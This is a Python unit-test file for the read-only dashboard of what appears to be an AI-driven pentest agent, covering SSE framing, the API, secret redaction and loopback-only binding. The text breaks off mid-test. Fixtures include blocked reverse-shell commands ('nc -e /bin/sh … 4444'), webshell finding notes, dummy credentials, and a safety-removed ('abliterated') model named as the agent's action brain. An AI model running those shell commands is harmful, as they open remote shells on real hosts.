"""Live dashboard tests — state shape, SSE framing, API, redaction, U1 split.

Covers the read-only dashboard package (``blazar_core.dashboard``) plus the v2
fields ``live_hud`` now emits. No test starts a scan, an attack or a command;
the server is exercised over a real loopback socket.
"""

from __future__ import annotations

import contextlib
import json
import re
import socket
import threading
import time
import unittest
import urllib.error
import urllib.request
from pathlib import Path
from tempfile import TemporaryDirectory
from unittest import mock

from agent_common import PolicyDecision, SessionState, upsert_finding
from blazar_core import live_hud
from blazar_core.dashboard import server as dash_server
from blazar_core.dashboard import state as dash_state

COOKIE_SECRET = "sessionid=TOPSECRETCOOKIEVALUE123"
BEARER_SECRET = "Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZG1pbiJ9.c2lnbmF0dXJl"


# ---------------------------------------------------------------------------
# fixtures
# ---------------------------------------------------------------------------


def rich_hud() -> dict:
    """A hand-written live_hud.json v2 payload with one proven + candidates."""
    return {
        "ts": "2026-11-26T12:00:00.000000Z",
        "schema_version": 2,
        "stage": 2,
        "session_mode": "normal",
        "approved": ["https://lab.example/"],
        "primary": "https://lab.example/",
        "scope_cleared": True,
        "exploit_phase_approved": True,
        "confirm_all_remaining": True,
        "recon_profile": "deep",
        "attack_profile": "deep",
        "step_budget": 20,
        "walk_budget": 12,
        "http_status": "ready",
        "web_attack_blocked": None,
        "findings_count": 6,
        "routes_open": 1,
        "last_command": "nmap -sT -p 80 lab.example",
        "last_exit": "ok",
        "tools_used": [{"name": "nmap", "count": 2, "last_cmd": "nmap -sT"}],
        "tools_unused": [{"name": "hydra"}],
        "tools_used_count": 1,
        "tools_catalog_count": 9,
        "tools_note": "unused != must-run-all",
        "mishaps": [
            {
                "kind": "always_block",
                "reason": "destructive primitive",
                "command": "nc -e /bin/sh 127.0.0.1 4444",
                "detail": "",
                "ts": "2026-11-26T11:59:00.000000Z",
            },
            {
                "kind": "schema_fail",
                "reason": "invalid ACTION JSON",
                "command": "",
                "detail": "empty rationale",
                "ts": "2026-11-26T11:59:30.000000Z",
            },
        ],
        "mishaps_count": 2,
        "chat_tail": [],
        "action_brain": {
            "backend": "vllm",
            "model": "huihui-qwen3.5-9b-abliterated-awq",
            "base_url": "http://127.0.0.1:8000/v1",
            "healthy": True,
            "wired": "vllm",
            "checked_at": "2026-11-26T12:00:00Z",
        },
        "signal_chips": [
            {"id": "n10", "label": "oast"},
            {"id": "n59", "label": "vllm:ok"},
        ],
        "next_tip": "N53 PTT: /admin × sqli — evidence pending",
        "n34": {"breaker": "ok", "drain_paused": False},
        "last_thought": {
            "rationale": "probe /admin because sqli_candidate",
            "objective": "escalate",
            "command": "blazar-attack sqli",
        },
        "dashboard": {
            "schema": 2,
            "todos": ["confirm scope", "retest /admin"],
            "budget": {
                "step_budget": 20,
                "walk_budget": 12,
                "commands_executed": 7,
                "consumed_is_estimate": True,
            },
            "last_output": {
                "evidence_id": "obs-007",
                "command": "curl -s https://lab.example/admin",
                "tail": "HTTP/1.1 200 OK",
                "inconclusive": False,
            },
            "coverage": {
                "total": 4,
                "counts": {
                    "proven": 1,
                    "evidence": 0,
                    "attempted": 1,
                    "blocked": 0,
                    "uncovered": 2,
                },
                "covered": 2,
                "pct": 50.0,
                "cells": [
                    {
                        "key": "/admin||sqli|",
                        "path": "/admin",
                        "param": "",
                        "vector": "sqli",
                        "role": "",
                        "state": "proven",
                        "source": "seed",
                        "evidence": True,
                    }
                ],
                "truncated": False,
            },
        },
        "n50": {"live_dashboard": True},
    }

@contextlib.contextmanager
def dashboard_server(state_payload: dict | None = None, *, interval_s: float = 0.25):
    """Spin a real loopback server on an ephemeral port for one test."""
    payload = state_payload if state_payload is not None else {}

    def _state():
        return dict(payload)

    httpd, hub = dash_server.make_server(
        host="127.0.0.1", port=0, interval_s=interval_s, state_fn=_state
    )
    hub.start()
    thread = threading.Thread(target=httpd.serve_forever, kwargs={"poll_interval": 0.05})
    thread.daemon = True
    thread.start()
    port = httpd.server_address[1]
    try:
        yield f"http://127.0.0.1:{port}", hub
    finally:
        hub.stop()
        httpd.shutdown()
        httpd.server_close()
        thread.join(timeout=3)


def _get(url: str, timeout: float = 10.0) -> tuple[int, bytes, str]:
    req = urllib.request.Request(url, headers={"Accept": "*/*"})
    with urllib.request.urlopen(req, timeout=timeout) as resp:  # noqa: S310 — loopback test URL
        return int(resp.status), resp.read(), resp.headers.get("Content-Type", "")


# ---------------------------------------------------------------------------
# 1. state snapshot shape
# ---------------------------------------------------------------------------


class TestStateShape(unittest.TestCase):
    REQUIRED_KEYS = {
        "schema",
        "generated_at",
        "read_only",
        "hud",
        "agent",
        "last_output",
        "workers",
        "waves",
        "tests",
        "alerts",
        "git",
        "todos",
        "coverage",
        "labs",
        "chips",
        "tools",
    }
    AGENT_KEYS = {
        "stage",
        "mode",
        "primary",
        "approved",
        "scope_cleared",
        "exploit_phase_approved",
        "confirm_all_remaining",
        "recon_profile",
        "attack_profile",
        "http_status",
        "gate",
        "breaker",
        "drain_paused",
        "budget",
        "brain",
        "findings_count",
        "routes_open",
        "coverage_pct",
        "chips",
        "next_tip",
        "last_command",
        "last_exit",
        "thought",
    }

    def test_snapshot_has_every_panel_key(self) -> None:
        with TemporaryDirectory() as tmp:
            hud = Path(tmp) / "live_hud.json"
            hud.write_text(json.dumps(rich_hud()), encoding="utf-8")
            with mock.patch.object(dash_state, "collect_workers", return_value=[]):
                snap = dash_state.build_state(
                    hud_path=hud,
                    logs_dir=Path(tmp),
                    reports_dir=Path(tmp),
                    include_git=False,
                )
        self.assertTrue(self.REQUIRED_KEYS.issubset(snap.keys()), snap.keys())
        self.assertTrue(self.AGENT_KEYS.issubset(snap["agent"].keys()))
        self.assertTrue(snap["read_only"])
        self.assertEqual(snap["schema"], live_hud.DASHBOARD_SCHEMA_VERSION)

        agent = snap["agent"]
        self.assertEqual(agent["stage"], 2)
        self.assertEqual(agent["brain"]["backend"], "vllm")
        self.assertEqual(agent["brain"]["model"], "huihui-qwen3.5-9b-abliterated-awq")
        self.assertEqual(agent["budget"]["step_budget"], 20)
        self.assertEqual(agent["budget"]["walk_budget"], 12)
        self.assertEqual([c["id"] for c in snap["chips"]], ["n10", "n59"])

        # coverage counts by state + percentage
        cov = snap["coverage"]
        self.assertEqual(cov["total"], 4)
        self.assertEqual(cov["counts"]["proven"], 1)
        self.assertEqual(cov["counts"]["uncovered"], 2)
        self.assertEqual(cov["pct"], 50.0)

        # alerts carry both HUD mishaps with severities
        kinds = {a["kind"]: a["severity"] for a in snap["alerts"]}
        self.assertEqual(kinds.get("always_block"), "critical")
        self.assertEqual(kinds.get("schema_fail"), "warn")

    def test_empty_state_is_still_well_formed(self) -> None:
        with TemporaryDirectory() as tmp:
            with mock.patch.object(dash_state, "collect_workers", return_value=[]):
                snap = dash_state.build_state(
                    hud_path=Path(tmp) / "missing.json",
                    session_path=Path(tmp) / "no-session.json",
                    logs_dir=Path(tmp),
                    reports_dir=Path(tmp),
                    include_git=False,
                )
        self.assertTrue(self.REQUIRED_KEYS.issubset(snap.keys()))
        self.assertEqual(snap["agent"]["stage"], 0)
        self.assertEqual(snap["chips"], [])
        self.assertEqual(snap["alerts"], [])
        self.assertEqual(snap["coverage"]["total"], 0)
        self.assertEqual(snap["todos"], [])
        self.assertNotIn("access", snap)
        self.assertFalse(snap["waves"]["available"])
        self.assertFalse(snap["tests"]["available"])
        self.assertFalse(snap["git"]["available"])

    def test_live_hud_v2_block_is_additive(self) -> None:
        st = SessionState(mode="normal", exploit_phase_approved=True)
        upsert_finding(st, tag="sqli_candidate", source="t", note="id=1 error")
        snap = live_hud.build_live_hud(st, ["https://lab.example/"])
        # Old contract still intact
        for legacy_key in ("stage", "approved", "mishaps", "signal_chips", "n31", "n50"):
            self.assertIn(legacy_key, snap)
        # v2 additions
        self.assertEqual(snap["schema_version"], 2)
        dash = snap["dashboard"]
        for key in ("todos", "coverage", "budget", "last_output"):
            self.assertIn(key, dash)
        # Recon-beta: the dashboard carries no Access block at all — there is no
        # Access capability on this edition, so no Access panel or access_lines.
        self.assertNotIn("access", dash)
        self.assertNotIn("access_line", snap)
        self.assertNotIn("access_lines", snap)


# ---------------------------------------------------------------------------
# 2. /api/state JSON
# ---------------------------------------------------------------------------


class TestApiState(unittest.TestCase):
    def test_api_state_serves_json(self) -> None:
        payload = dash_state.build_state(
            hud_path=Path("/nonexistent/hud.json"), include_git=False
        )
        with dashboard_server(payload) as (url, _hub):
            status, body, ctype = _get(url + "/api/state")
        self.assertEqual(status, 200)
        self.assertIn("application/json", ctype)
        doc = json.loads(body)
        self.assertTrue(doc["read_only"])
        self.assertIn("rev", doc)
        self.assertIn("stale", doc)
        self.assertFalse(doc["stale"]["stale"])

    def test_healthz_and_index(self) -> None:
        with dashboard_server({}) as (url, _hub):
            status, body, ctype = _get(url + "/healthz")
            self.assertEqual(status, 200)
            self.assertTrue(json.loads(body)["ok"])
            self.assertTrue(json.loads(body)["read_only"])

            status, body, ctype = _get(url + "/")
            self.assertEqual(status, 200)
            self.assertIn("text/html", ctype)
            self.assertIn(b"BLAZAR", body)
            self.assertIn(b"/assets/app.js", body)

    def test_assets_served_and_traversal_refused(self) -> None:
        with dashboard_server({}) as (url, _hub):
            status, body, ctype = _get(url + "/assets/app.css")
            self.assertEqual(status, 200)
            self.assertIn("text/css", ctype)
            self.assertIn(b"--bg", body)

            status, body, _ = _get(url + "/assets/app.js")
            self.assertEqual(status, 200)
            self.assertIn(b"EventSource", body)

            for bad in ("/assets/../server.py", "/assets/%2e%2e/state.py"):
                with self.assertRaises(urllib.error.HTTPError) as ctx:
                    _get(url + bad)
                self.assertIn(ctx.exception.code, (403, 404))

    def test_no_mutating_endpoints(self) -> None:
        with dashboard_server({}) as (url, _hub):
            for method in ("POST", "PUT", "PATCH", "DELETE"):
                req = urllib.request.Request(
                    url + "/api/state", data=b"{}", method=method
                )
                with self.assertRaises(urllib.error.HTTPError) as ctx:
                    urllib.request.urlopen(req, timeout=5)  # noqa: S310
                self.assertEqual(ctx.exception.code, 405)


# ---------------------------------------------------------------------------
# 3. SSE framing
# ---------------------------------------------------------------------------


class TestSseStream(unittest.TestCase):
    def test_events_endpoint_frames_two_events(self) -> None:
        payload = dash_state.build_state(
            hud_path=Path("/nonexistent/hud.json"), include_git=False
        )
        with dashboard_server(payload, interval_s=0.3) as (url, hub):
            # Force the producer to have published at least once.
            hub.refresh()

            host, port = url.replace("http://", "").split(":")
            conn = socket.create_connection((host, int(port)), timeout=10)
            conn.sendall(
                b"GET /events HTTP/1.1\r\nHost: 127.0.0.1\r\n"
                b"Accept: text/event-stream\r\n\r\n"
            )

            chunks: list[bytes] = []
            deadline = time.time() + 12
            while time.time() < deadline and len(chunks) < 3:
                try:
                    data = conn.recv(65536)
                except socket.timeout:
                    break
                if not data:
                    break
                chunks.append(data)
                # Stop once two state events are buffered.
                if b"".join(chunks).count(b"event: state") >= 2:
                    break
            conn.close()

        raw = b"".join(chunks)
        head, _, stream = raw.partition(b"\r\n\r\n")
        self.assertIn(b"200", head)
        self.assertIn(b"text/event-stream", head)
        self.assertIn(b"event: state", stream)

        # SSE framing: at least two events, each with `data: <json>` + blank line.
        events = [
            block for block in stream.split(b"\n\n") if b"event: state" in block
        ]
        self.assertGreaterEqual(len(events), 2, raw[:600])
        for block in events:
            self.assertRegex(block.decode("utf-8", "replace"), r"(?m)^event: state$")
            data_lines = [
                ln for ln in block.splitlines() if ln.startswith(b"data: ")
            ]
            self.assertEqual(len(data_lines), 1)
            doc = json.loads(data_lines[0][len(b"data: "):])
            self.assertIn("rev", doc)
            self.assertIn("generated_at", doc)

    def test_sse_frame_helper_is_well_formed(self) -> None:
        frame = dash_server.sse_frame("state", {"rev": 3, "x": "y"})
        text = frame.decode("utf-8")
        self.assertTrue(text.startswith("retry: "))
        self.assertIn("event: state\n", text)
        data_line = [ln for ln in text.splitlines() if ln.startswith("data: ")][0]
        self.assertEqual(json.loads(data_line[len("data: "):]), {"rev": 3, "x": "y"})
        self.assertTrue(text.endswith("\n\n"))
        # Single-line data keeps the frame unambiguous even for multi-line text.
        frame2 = dash_server.sse_frame("state", {"note": "line1\nline2"})
        self.assertEqual(frame2.decode("utf-8").count("\n\n"), 1)

    def test_hub_broadcast_reaches_subscribers(self) -> None:
        hub = dash_server.DashboardHub(
            interval_s=0.25, state_fn=lambda: {"generated_at": "2026-11-26T12:00:00Z"}
        )
        sub = hub.subscribe()
        frame = hub.refresh()
        got = sub.get(timeout=3)
        hub.unsubscribe(sub)
        self.assertEqual(got["rev"], frame["rev"])
        self.assertEqual(hub.client_count, 0)


# ---------------------------------------------------------------------------
# 4. redaction
# ---------------------------------------------------------------------------


class TestRedaction(unittest.TestCase):
    def test_cookie_and_bearer_never_reach_payload(self) -> None:
        st = SessionState(mode="normal")
        st.http_cookie = COOKIE_SECRET
        st.http_basic = "admin:hunter2"
        st.http_cookie_b = "sessionid=BVALUE"
        st.executed_commands = [f"curl -b '{COOKIE_SECRET}' https://lab.example/"]
        st.todos = [f"retest with {COOKIE_SECRET}"]
        upsert_finding(
            st, tag="http_headers", source="t", note=f"sent {COOKIE_SECRET}"
        )
        st.evidence_refs = [
            {
                "id": "obs-001",
                "command": f"curl -H 'Authorization: {BEARER_SECRET}' https://lab.example/",
                "excerpt": f"Cookie: {COOKIE_SECRET} → 200",
                "inconclusive": False,
            }
        ]
        hud = live_hud.build_live_hud(st, ["https://lab.example/"])
        with TemporaryDirectory() as tmp:
            hud_path = Path(tmp) / "live_hud.json"
            hud_path.write_text(json.dumps(hud), encoding="utf-8")
            snap = dash_state.build_state(
                hud_path=hud_path,
                logs_dir=Path(tmp),
                reports_dir=Path(tmp),
                include_git=False,
            )

        blob = json.dumps(snap)
        self.assertNotIn("TOPSECRETCOOKIEVALUE123", blob)
        self.assertNotIn("hunter2", blob)
        self.assertNotIn("sessionid=BVALUE", blob)
        self.assertNotIn("eyJhbGciOiJIUzI1NiJ9", blob)

    def test_bridge_session_cookie_is_not_copied(self) -> None:
        with TemporaryDirectory() as tmp:
            session_path = Path(tmp) / "active.json"
            session_path.write_text(
                json.dumps(
                    {
                        "approved": ["https://lab.example/"],
                        "session": {
                            "mode": "normal",
                            "http_cookie": COOKIE_SECRET,
                            "http_basic": "admin:hunter2",
                            "http_cookie_b": "sessionid=BVALUE",
                            "todos": ["step one"],
                            "findings": [
                                {"tag": "login_candidate", "note": "/login", "source": "t"}
                            ],
                        },
                    }
                ),
                encoding="utf-8",
            )
            snap = dash_state.build_state(
                hud_path=Path(tmp) / "absent.json",
                session_path=session_path,
                logs_dir=Path(tmp),
                reports_dir=Path(tmp),
                include_git=False,
            )
        blob = json.dumps(snap)
        self.assertNotIn("TOPSECRETCOOKIEVALUE123", blob)
        self.assertNotIn("hunter2", blob)
        self.assertNotIn("sessionid=BVALUE", blob)
        # Useful non-secret state still flows through the fallback path.
        self.assertEqual(snap["todos"], ["step one"])
        self.assertEqual(snap["agent"]["stage"], 1)

    def test_proven_access_secret_is_shown(self) -> None:
        """Reports policy: U1-proven notes keep their proof detail."""
        st = SessionState(mode="normal")
        upsert_finding(
            st,
            tag="access_proof",
            source="t",
            note="webshell /shell.php uid=33(www-data) password=Sup3rS3cret",
        )
        access = live_hud.build_dashboard_access_block(st, ["https://lab.example/"])
        self.assertEqual(len(access["proofs"]), 1)
        self.assertIn("Sup3rS3cret", access["proofs"][0]["note"])

    def test_always_block_patterns_never_exported(self) -> None:
        st = SessionState(mode="normal")
        decision = PolicyDecision(
            False, "blocked", "destructive primitive", False
        )
        hud = live_hud.build_live_hud(
            st, ["localhost"], last_policy=decision, last_command="nc -e /bin/sh x 4444"
        )
        with TemporaryDirectory() as tmp:
            hud_path = Path(tmp) / "live_hud.json"
            hud_path.write_text(json.dumps(hud), encoding="utf-8")
            snap = dash_state.build_state(
                hud_path=hud_path,
                logs_dir=Path(tmp),
                reports_dir=Path(tmp),
                include_git=False,
            )
        blob = json.dumps(snap)
        self.assertNotIn("ALWAYS_BLOCK_PATTERNS", blob)
        self.assertIn("always_block", blob)


# ---------------------------------------------------------------------------
# 5. candidate vs proven separation
# ---------------------------------------------------------------------------


class TestCandidateVsProven(unittest.TestCase):
    def test_candidates_never_land_in_proofs(self) -> None:
        st = SessionState(mode="normal")
        upsert_finding(st, tag="sqli_candidate", source="t", note="id=1 error")
        upsert_finding(st, tag="cors_candidate", source="t", note="ACAO echo")
        upsert_finding(st, tag="idor_proven", source="t", note="foreign object 42")
        upsert_finding(
            st, tag="access_proof", source="t", note="nuclei CVE-2020-2551 detect"
        )
        block = live_hud.build_dashboard_access_block(st, ["https://lab.example/"])
        self.assertEqual(block["proofs"], [])
        self.assertEqual(block["proof_count"], 0)
        tags = {row["tag"] for row in block["signals"]}
        self.assertIn("sqli_candidate", tags)
        self.assertIn("cors_candidate", tags)
        self.assertIn("access_proof", tags)  # unverified proof stays a signal
        proven = {row["tag"] for row in block["proven_tags"]}
        self.assertIn("idor_proven", proven)
        # Every non-Access row must be explicitly marked as such.
        for row in block["signals"] + block["proven_tags"]:
            self.assertFalse(row["is_access"])

    def test_proven_access_is_sorted_and_classed(self) -> None:
        st = SessionState(mode="normal")
        upsert_finding(
            st, tag="access_proof", source="t", note="dom_xss_proven innerHTML sink executed"
        )
        upsert_finding(
            st, tag="access_proof", source="t", note="webshell /s.php uid=33(www-data)"
        )
        block = live_hud.build_dashboard_access_block(st, ["https://lab.example/"])
        self.assertEqual(len(block["proofs"]), 2)
        # RCE ranks above client-side (U1 rank order: RCE → … → XSS).
        self.assertEqual(block["proofs"][0]["class"], "rce")
        self.assertEqual(block["proofs"][-1]["class"], "client-side")
        for row in block["proofs"]:
            self.assertTrue(row["is_access"])

    def test_dashboard_renders_no_access_chrome(self) -> None:
        """Recon-beta has no Access capability — the dashboard must not render an
        Access panel, and the state snapshot must carry no ``access`` block."""
        assets = Path(__file__).resolve().parent / "blazar_core/dashboard/assets"
        html = (assets / "index.html").read_text(encoding="utf-8")
        app_js = (assets / "app.js").read_text(encoding="utf-8")
        self.assertNotIn("Access oracle (U1)", html)
        self.assertNotIn('data-panel="access"', html)
        self.assertNotIn("renderAccess", app_js)
        # Waves panel is pass/fail only — no mean-access stop bar / FA chrome.
        self.assertNotIn("stop bar · mean access", app_js)
        self.assertNotIn("false-Access target", app_js)
        self.assertNotIn("pill-fail\", \"FA\"", app_js)

        hud = rich_hud()
        with TemporaryDirectory() as tmp:
            hud_path = Path(tmp) / "live_hud.json"
            hud_path.write_text(json.dumps(hud), encoding="utf-8")
            snap = dash_state.build_state(
                hud_path=hud_path,
                logs_dir=Path(tmp),
                reports_dir=Path(tmp),
                include_git=False,
            )
        self.assertNotIn("access", snap)


# ---------------------------------------------------------------------------
# 6. stale indicator logic
# ---------------------------------------------------------------------------


class TestStaleIndicator(unittest.TestCase):
    def test_fresh_frame_is_not_stale(self) -> None:
        now = 1_800_000_000.0
        stamp = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(now - 1))
        info = dash_server.stale_info(
            {"generated_at": stamp}, now=now, interval_s=2.0
        )
        self.assertEqual(info["age_s"], 1)
        self.assertFalse(info["stale"])

    def test_old_frame_is_stale(self) -> None:
        now = 1_800_000_000.0
        stamp = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(now - 120))
        info = dash_server.stale_info(
            {"generated_at": stamp}, now=now, interval_s=2.0
        )
        self.assertEqual(info["age_s"], 120)
        self.assertTrue(info["stale"])
        self.assertEqual(info["threshold_s"], dash_server.stale_after_seconds(2.0))

    def test_missing_timestamp_counts_as_stale(self) -> None:
        info = dash_server.stale_info({}, interval_s=2.0)
        self.assertIsNone(info["age_s"])
        self.assertTrue(info["stale"])

    def test_threshold_scales_with_interval_and_floors(self) -> None:
        self.assertEqual(dash_server.stale_after_seconds(2.0), 10.0)
        self.assertGreater(dash_server.stale_after_seconds(30.0), 100.0)
        self.assertEqual(dash_server.stale_after_seconds(0.1), dash_server.STALE_MIN_S)

    def test_frame_carries_stale_block(self) -> None:
        hub = dash_server.DashboardHub(interval_s=2.0, state_fn=lambda: {})
        frame = hub.refresh()
        self.assertIn("stale", frame)
        self.assertIn("threshold_s", frame["stale"])

    def test_ui_renders_stale_conn_state(self) -> None:
        js = (
            Path(__file__).resolve().parent / "blazar_core/dashboard/assets/app.js"
        ).read_text(encoding="utf-8")
        self.assertIn("producer stopped", js)
        self.assertIn("is-stale", js)
        self.assertIn("EventSource", js)
        self.assertIn("/api/state", js)


# ---------------------------------------------------------------------------
# 7. server + config rails
# ---------------------------------------------------------------------------


class TestServerRails(unittest.TestCase):
    def test_bind_is_loopback_only(self) -> None:
        for bad in ("0.0.0.0", "::", "10.0.0.5", "192.168.1.2", ""):
            with self.assertRaises(ValueError):
                dash_server.validate_bind_host(bad)
        for good in ("127.0.0.1", "localhost", "::1"):
            self.assertEqual(dash_server.validate_bind_host(good), good)

    def test_default_endpoint_contract(self) -> None:
        self.assertEqual(dash_server.DEFAULT_HOST, "127.0.0.1")
        self.assertEqual(dash_server.DEFAULT_PORT, 8787)
        self.assertEqual(dash_server.DEFAULT_INTERVAL_S, 2.0)

    def test_port_and_interval_env_parsing(self) -> None:
        self.assertEqual(dash_server.resolve_port("9001"), 9001)
        self.assertEqual(dash_server.resolve_port(None), 8787)
        self.assertEqual(dash_server.resolve_port("nope"), 8787)
        self.assertEqual(dash_server.resolve_port("99999"), 8787)
        self.assertEqual(dash_server.parse_interval("0.5"), 0.5)
        self.assertEqual(dash_server.parse_interval("0.01"), 0.25)
        self.assertEqual(dash_server.parse_interval("bad"), 2.0)

    def test_server_never_writes_to_the_tool(self) -> None:
        """The dashboard must only read: no writes to logs/ or reports/."""
        with TemporaryDirectory() as tmp:
            logs = Path(tmp) / "logs"
            reports = Path(tmp) / "reports"
            logs.mkdir()
            reports.mkdir()
            before = {p.name for p in logs.iterdir()} | {p.name for p in reports.iterdir()}
            with dashboard_server({}) as (url, _hub):
                _get(url + "/api/state")
                _get(url + "/")
            after = {p.name for p in logs.iterdir()} | {p.name for p in reports.iterdir()}
        self.assertEqual(before, after)


# ---------------------------------------------------------------------------
# 8. observation collectors (waves, tests, labs, git, workers)
# ---------------------------------------------------------------------------


class TestCollectors(unittest.TestCase):
    def test_wave_progress_from_blind_json(self) -> None:
        with TemporaryDirectory() as tmp:
            logs = Path(tmp)
            (logs / "n74-ollama-multi.json").write_text(
                json.dumps(
                    {
                        "rows": [
                            {
                                "scenario_id": "rot_a",
                                "dual": {"access_rate": 1.0, "false_access": False},
                            },
                            {
                                "scenario_id": "rot_b",
                                "dual": {"access_rate": 1.0, "false_access": False},
                            },
                            {
                                "scenario_id": "rot_c",
                                "dual": {"access_rate": 0.5, "false_access": True},
                            },
                        ]
                    }
                ),
                encoding="utf-8",
            )
            waves = dash_state.collect_wave_progress(
                logs_dir=logs, reports_dir=logs
            )
        self.assertTrue(waves["available"])
        self.assertEqual(waves["wave_total"], 3)
        self.assertEqual(waves["pass_count"], 2)
        self.assertEqual(waves["fail_count"], 1)
        self.assertEqual(waves["false_access"], 1)
        self.assertAlmostEqual(waves["mean_access_rate"], 83.3, places=1)
        self.assertFalse(waves["stop_bar"]["met"])
        self.assertFalse(waves["stop_bar"]["false_access_met"])

    def test_wave_progress_meets_stop_bar(self) -> None:
        with TemporaryDirectory() as tmp:
            logs = Path(tmp)
            (logs / "eval_run.json").write_text(
                json.dumps(
                    {
                        "rows": [
                            {"scenario_id": f"s{i}", "access_rate": 1.0, "false_access": False}
                            for i in range(6)
                        ]
                    }
                ),
                encoding="utf-8",
            )
            waves = dash_state.collect_wave_progress(logs_dir=logs, reports_dir=logs)
        self.assertEqual(waves["pass_rate"], 100.0)
        self.assertEqual(waves["false_access"], 0)
        self.assertTrue(waves["stop_bar"]["met"])

    def test_wave_progress_from_markdown_report(self) -> None:
        with TemporaryDirectory() as tmp:
            logs = Path(tmp)
            (logs / "n74-ollama-multi-report.md").write_text(
                "\n".join(
                    [
                        "| Scenario | Access% | Log% | FA |",
                        "|----------|---------|------|----|",
                        "| `rot_xss` | 100% | 90% | False |",
                        "| `rot_sqli` | 50% | 40% | True |",
                    ]
                ),
                encoding="utf-8",
            )
            waves = dash_state.collect_wave_progress(logs_dir=logs, reports_dir=logs)
        self.assertTrue(waves["available"])
        self.assertEqual(waves["wave_total"], 2)
        self.assertEqual(waves["pass_count"], 1)
        self.assertEqual(waves["false_access"], 1)

    def test_parse_test_log(self) -> None:
        ok = "....\n----\nRan 42 tests in 1.204s\n\nOK\n"
        parsed = dash_state.parse_test_log(ok)
        self.assertIsNotNone(parsed)
        assert parsed is not None
        self.assertTrue(parsed["ok"])
        self.assertEqual(parsed["ran"], 42)
        self.assertIn("Ran 42 tests", parsed["summary"])

        failed = "Ran 5 tests in 0.5s\n\nFAILED (failures=2)\n"
        parsed = dash_state.parse_test_log(failed)
        assert parsed is not None
        self.assertFalse(parsed["ok"])
        self.assertIn("failures=2", parsed["summary"])

        self.assertIsNone(dash_state.parse_test_log("no summary here"))

    def test_collect_test_results_reads_logs(self) -> None:
        with TemporaryDirectory() as tmp:
            logs = Path(tmp)
            (logs / "unit-2026.log").write_text(
                "Ran 9 tests in 0.9s\n\nOK\n", encoding="utf-8"
            )
            res = dash_state.collect_test_results(logs_dir=logs, reports_dir=logs)
        self.assertTrue(res["available"])
        self.assertEqual(res["rows"][0]["name"], "unit-2026.log")
        self.assertTrue(res["rows"][0]["ok"])

    def test_lab_manifests_discovered_with_results(self) -> None:
        with TemporaryDirectory() as tmp:
            scen = Path(tmp) / "scenarios"
            lab = Path(tmp) / "vuln_lab"
            scen.mkdir()
            lab.mkdir()
            (scen / "dvwa_sqli.json").write_text(
                json.dumps(
                    {
                        "id": "dvwa_sqli",
                        "name": "DVWA",
                        "target": "http://127.0.0.1/dvwa/",
                        "expected_access_tags": ["sqli_dumped", "access_proof"],
                    }
                ),
                encoding="utf-8",
            )
            (lab / "rot_xss.json").write_text(
                json.dumps(
                    {
                        "id": "rot_xss",
                        "seed": 7,
                        "expected_access_tags": ["xss_exploited"],
                    }
                ),
                encoding="utf-8",
            )
            labs = dash_state.collect_lab_manifests(
                scenario_dir=scen, vuln_lab_dir=lab
            )
        ids = {row["id"]: row for row in labs}
        self.assertIn("dvwa_sqli", ids)
        self.assertIn("rot_xss", ids)
        self.assertEqual(ids["dvwa_sqli"]["tier"], "suite")
        self.assertEqual(ids["rot_xss"]["tier"], "lab")
        self.assertIn("sqli_dumped", ids["dvwa_sqli"]["expected_access_tags"])

    def test_git_collector_fails_open(self) -> None:
        with TemporaryDirectory() as tmp:
            git = dash_state.collect_git(
                root=Path(tmp), with_prs=False, timeout=2.0
            )
        self.assertFalse(git["available"])
        self.assertTrue(git["error"])

    def test_workers_collector_ignores_unrelated_processes(self) -> None:
        rows = dash_state.collect_workers()
        self.assertIsInstance(rows, list)
        for row in rows:
            self.assertIn("pid", row)
            self.assertIn("kind", row)
            self.assertIn("elapsed_s", row)


# ---------------------------------------------------------------------------
# 9. walk consumption derivation (read-only, from live_trace.jsonl)
# ---------------------------------------------------------------------------


class TestWalkConsumption(unittest.TestCase):
    def _write_trace(self, path: Path, rows: list[dict]) -> Path:
        path.write_text(
            "\n".join(json.dumps(r) for r in rows) + "\n", encoding="utf-8"
        )
        return path

    def test_two_boundaries_reset_the_count(self) -> None:
        """A new boundary restarts consumption; earlier rows stop counting."""
        with TemporaryDirectory() as tmp:
            trace = self._write_trace(
                Path(tmp) / "live_trace.jsonl",
                [
                    # Walk before any boundary: counted from zero.
                    {"executed": True, "rationale": "stage1 dns", "ts": "t0"},
                    # Boundary 1 → reset.
                    {"executed": True, "rationale": "stage2 enter", "ts": "t1"},
                    {"executed": True, "rationale": "probe /admin", "ts": "t2"},
                    {"executed": True, "rationale": "probe /login", "ts": "t3"},
                    {"executed": False, "rationale": "declined", "ts": "t4"},
                    # Boundary 2 → reset again.
                    {"executed": True, "rationale": "n32 keep digging", "ts": "t5"},
                    {"executed": True, "rationale": "retry /admin", "ts": "t6"},
                    {"executed": True, "rationale": "retry /login", "ts": "t7"},
                    {"executed": True, "rationale": "retry /upload", "ts": "t8"},
                ],
            )
            walk = dash_state.derive_walk_consumption(trace)

        self.assertTrue(walk["available"])
        self.assertTrue(walk["boundary"])
        # Only the three executed rows after boundary 2 count.
        self.assertEqual(walk["consumed"], 3)
        self.assertEqual(walk["boundary_ts"], "t5")
        self.assertEqual(walk["rows_in_walk"], 3)
        self.assertFalse(walk["lower_bound"])
        self.assertEqual(walk["rows_scanned"], 9)

    def test_count_without_any_boundary(self) -> None:
        with TemporaryDirectory() as tmp:
            trace = self._write_trace(
                Path(tmp) / "live_trace.jsonl",
                [
                    {"executed": True, "rationale": "a", "ts": "t0"},
                    {"executed": True, "rationale": "b", "ts": "t1"},
                ],
            )
            walk = dash_state.derive_walk_consumption(trace)
        self.assertEqual(walk["consumed"], 2)
        self.assertFalse(walk["boundary"])

    def test_null_intent_rows_mark_a_lower_bound(self) -> None:
        """Stage-1 autopilot publishes executed:null intent rows → lower bound."""
        with TemporaryDirectory() as tmp:
            trace = self._write_trace(
                Path(tmp) / "live_trace.jsonl",
                [
                    {"executed": True, "rationale": "stage2 enter", "ts": "t0"},
                    {"executed": True, "rationale": "ran", "ts": "t1"},
                    {"executed": None, "rationale": "autopilot intent", "ts": "t2"},
                    {"executed": True, "rationale": "ran again", "ts": "t3"},
                ],
            )
            walk = dash_state.derive_walk_consumption(trace)
        self.assertEqual(walk["consumed"], 2)
        self.assertTrue(walk["lower_bound"])

    def test_lower_bound_clears_after_a_new_boundary(self) -> None:
        with TemporaryDirectory() as tmp:
            trace = self._write_trace(
                Path(tmp) / "live_trace.jsonl",
                [
